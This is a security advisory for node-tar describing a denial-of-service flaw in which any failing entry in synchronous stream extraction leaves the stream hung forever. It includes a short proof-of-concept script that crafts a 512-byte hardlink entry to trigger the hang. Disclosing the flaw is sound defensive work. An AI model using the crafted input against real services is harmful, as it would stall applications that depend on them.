---
id: "ghsa-25mm-r35j-6hgm"
title: "GHSA-25mm-r35j-6hgm: node-tar UnpackSync never completes sync-stream extraction after any failing entry (PEND/UNPEND imbalance)"
aliases:
  - "GHSA-25mm-r35j-6hgm"
  - "CVE-2026-140252"
order: 79738798
ghsa:
  id: "GHSA-25mm-r35j-6hgm"
  severity: "HIGH"
  published: "2026-12-01T19:27:34Z"
  modified: "2026-12-01T19:27:34Z"
  ecosystems:
    - "npm"
  packages:
    - "tar"
  cwes:
    - "CWE-667"
    - "CWE-696"
    - "CWE-911"
---

# GHSA-25mm-r35j-6hgm: node-tar UnpackSync never completes sync-stream extraction after any failing entry (PEND/UNPEND imbalance)

| Field | Value |
| --- | --- |
| Advisory | GHSA-25mm-r35j-6hgm |
| Aliases | CVE-2026-140252 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-667](https://cwe.mitre.org/data/definitions/667.html), [CWE-696](https://cwe.mitre.org/data/definitions/696.html), [CWE-911](https://cwe.mitre.org/data/definitions/911.html) |
| Published | 2026-12-01T19:27:34Z |
| Modified | 2026-12-01T19:27:34Z |
| Reviewed by GitHub | 2026-12-01T19:27:34Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | tar | introduced 7.5.22, fixed 8.0.0 |  |

## Details

##### Summary
When node-tar's synchronous stream extraction (`tar.x({ sync: true })` without the `file` option, or a directly-constructed `UnpackSync` stream) processes any archive entry that fails, the stream never emits `end`, `finish`, or `close`. A single failing entry, for example a hardlink whose target does not exist (one 512-byte entry), emits a `TAR_ENTRY_ERROR` warning and then hangs the stream. Consumers that await stream completion hang indefinitely on hostile or merely damaged input, with no error to catch because the warning is non-fatal by design.

##### Details
`Unpack` (async) brackets each entry's filesystem work with `[PEND]()` / `[UNPEND]()` to hold the stream open until every entry settles; `[MAYBECLOSE]` emits completion only when `PENDING === 0`:

```ts
// src/unpack.ts:244-246
[MAYBECLOSE]() { if (this[ENDED] && this[PENDING] === 0) { /* emit prefinish/finish/end */ } }
// src/unpack.ts:436-447  (inherited by UnpackSync)
[ONERROR](er, entry) {
  if (er.name === 'CwdError') this.emit('error', er)
  else { this.warn('TAR_ENTRY_ERROR', er, { entry }); this[UNPEND](); entry.resume() }   // PENDING--
}
// src/unpack.ts:728-729  async CHECKFS pends...
[CHECKFS](entry) { this[PEND](); ... }
```

`UnpackSync[CHECKFS]` (src/unpack.ts:901) performs the same work but never calls `[PEND]()`, yet `UnpackSync` does not override `[ONERROR]`, so it inherits the async handler that unconditionally calls `[UNPEND]()` on any non-`CwdError` entry failure. A single failing entry therefore drives `PENDING` to `-1`. Because `[MAYBECLOSE]` requires exactly `0`, the negative counter permanently suppresses `end` / `finish` / `close`. (A separate fall-through in the same method, a missing `return` after the `rmdir` branch at src/unpack.ts:953-954, double-invokes `MAKEFS` on a directory-replacement entry, producing two warnings and `PENDING = -2`.)

##### PoC
Validated on source main @ 2a22bfc and against the published npm package `tar@7.5.22`, Node v24.19.0.

```js
// npm i tar@7.5.22 ; node poc.cjs
const { Header, x } = require('tar'); const fs = require('fs')
const dir = '/tmp/sync-hang'; fs.rmSync(dir,{recursive:true,force:true}); fs.mkdirSync(dir,{recursive:true})
const b = Buffer.alloc(512)
new Header({ path:'ln', type:'Link', linkpath:'nonexistent', size:0, mode:0o644 }).encode(b,0)
const u = x({ sync: true, cwd: dir })          // the UnpackSync stream
let ended = false; const warns = []
u.on('end', ()=>ended=true); u.on('finish', ()=>ended=true); u.on('warn', c=>warns.push(c))
u.end(Buffer.concat([b, Buffer.alloc(1024)]))
setTimeout(()=>{ console.log(ended ? 'ENDED' : '*** HANG: end/finish never emitted', 'warnings=', warns); process.exit(0) }, 1500)
```

Observed:
```
*** HANG: end/finish never emitted   warnings= [ 'TAR_ENTRY_ERROR' ]
```
Controls in the same harness: the identical archive through the async file API (`x({ cwd, file })`) resolves with a single `TAR_ENTRY_ERROR`; an all-success archive through the sync-stream API ends normally and extracts its file. Disk state is fail-closed (the failing entry is simply not created).

##### Impact
Availability denial of service (permanent stream hang after a warning). No confidentiality or integrity effect and no incorrect data is written. The affected surface is narrow: only consumers that pipe into `new UnpackSync()` or the stream returned by `x({ sync: true })` (without `file`) and await `end` / `finish` / `close`. The default asynchronous API and the common file-based synchronous API (`x({ sync: true, file })`, which returns void) are unaffected. A single 512-byte crafted or damaged entry is enough to wedge an affected consumer.

## References

- WEB: <https://github.com/isaacs/node-tar/security/advisories/GHSA-25mm-r35j-6hgm>
- WEB: <https://github.com/isaacs/node-tar/commit/73b352e0010d6c99794ea7374800816a46d3bdb2>
- PACKAGE: <https://github.com/isaacs/node-tar>
- WEB: <https://github.com/isaacs/node-tar/releases/tag/v8.0.0>
